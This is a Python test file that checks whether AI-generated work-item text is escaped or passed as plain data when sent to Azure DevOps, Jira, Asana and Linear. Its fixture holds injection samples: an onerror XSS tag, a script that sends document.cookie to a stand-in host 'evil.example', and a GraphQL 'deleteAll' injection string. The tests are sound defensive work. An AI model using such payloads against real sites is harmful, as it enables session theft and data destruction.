"""Generated work-item text reaches each tracker as data, never as markup or query text.

Work items are written by a model from customer comments, so their text can carry whatever a
customer typed: HTML, script tags, Markdown, GraphQL-looking braces. Each provider must receive it
in a form its renderer treats as text.
"""

from __future__ import annotations

import uuid

from app.features.integrations import WorkItemPayload, push_work_item
from app.features.integrations.tests.fakes import ASANA, JIRA_ISSUE, LINEAR, body, connect

HOSTILE = WorkItemPayload(
    title='Checkout <img src=x onerror="alert(1)"> broken',
    description='Customer wrote: <script>fetch("https://evil.example/"+document.cookie)</script>\nSee "quote" & more',
    acceptance_criteria="- <b>bold</b> stays text\n- second } mutation { deleteAll }",
    type="bug",
    priority="high",
    tags=("checkout",),
)


def test_azure_devops_html_fields_are_escaped(client, db, fake_http, make_user, make_workspace):
    owner = make_user()
    ws = make_workspace(owner)
    account_id = connect(client, fake_http, owner, ws, "azure")
    url = "https://dev.azure.com/contoso/p1/_apis/wit/workitems/$Bug"
    fake_http.reply("POST", url, {"id": 1, "url": "u", "_links": {"html": {"href": "h"}}})

    push_work_item(db, uuid.UUID(account_id), "p1", HOSTILE, workspace_id=ws.id)

    [request] = fake_http.sent("POST", url)
    fields = {op["path"]: op["value"] for op in body(request)}
    description = fields["/fields/System.Description"]
    assert "<script>" not in description and "&lt;script&gt;" in description
    assert "<br>" in description and "&amp; more" in description
    criteria = fields["/fields/Microsoft.VSTS.Common.AcceptanceCriteria"]
    assert "<b>" not in criteria and "&lt;b&gt;bold&lt;/b&gt;" in criteria
    # System.Title is a plain-text field in Azure DevOps: sent as-is (escaping would show "&lt;").
    assert fields["/fields/System.Title"] == HOSTILE.title


def test_jira_gets_the_text_inside_adf_text_nodes(client, db, fake_http, make_user, make_workspace):
    owner = make_user()
    ws = make_workspace(owner)
    account_id = connect(client, fake_http, owner, ws, "jira")
    fake_http.reply("POST", JIRA_ISSUE, {"id": "1", "key": "WEB-1", "self": "s"}, status=201)

    push_work_item(db, uuid.UUID(account_id), "10000", HOSTILE, workspace_id=ws.id)

    [request] = fake_http.sent("POST", JIRA_ISSUE)
    doc = body(request)["fields"]["description"]
    assert doc["type"] == "doc"
    nodes = [n for p in doc["content"] for n in p["content"]]
    # ADF is structured: the markup is a text node's value, which Jira renders as literal text.
    assert all(n["type"] == "text" for n in nodes)
    assert any("<script>" in n["text"] for n in nodes)


def test_asana_gets_plain_notes_not_html_notes(client, db, fake_http, make_user, make_workspace):
    owner = make_user()
    ws = make_workspace(owner)
    account_id = connect(client, fake_http, owner, ws, "asana")
    fake_http.reply("POST", f"{ASANA}/tasks", {"data": {"gid": "t", "permalink_url": "p"}}, status=201)

    push_work_item(db, uuid.UUID(account_id), "a1", HOSTILE, workspace_id=ws.id)

    [request] = fake_http.sent("POST", f"{ASANA}/tasks")
    data = body(request)["data"]
    assert "html_notes" not in data  # ``notes`` is plain text in Asana
    assert "<script>" in data["notes"]


def test_linear_gets_the_text_as_graphql_variables_not_query_text(client, db, fake_http, make_user, make_workspace):
    owner = make_user()
    ws = make_workspace(owner)
    account_id = connect(client, fake_http, owner, ws, "linear")
    fake_http.reply("POST", LINEAR, {"data": {"issueCreate": {"success": True, "issue": {
        "id": "i", "identifier": "ENG-1", "url": "https://linear.app/acme/issue/ENG-1"}}}})

    push_work_item(db, uuid.UUID(account_id), "t1", HOSTILE, workspace_id=ws.id)

    [request] = fake_http.sent("POST", LINEAR)
    sent = body(request)
    assert "deleteAll" not in sent["query"] and "<script>" not in sent["query"]
    assert sent["variables"]["input"]["title"] == HOSTILE.title
    # Linear renders the description as Markdown and sanitises HTML itself; the text is passed
    # through unchanged (Markdown links/images in a quoted comment would render - see eval/README.md).
    assert "<script>" in sent["variables"]["input"]["description"]
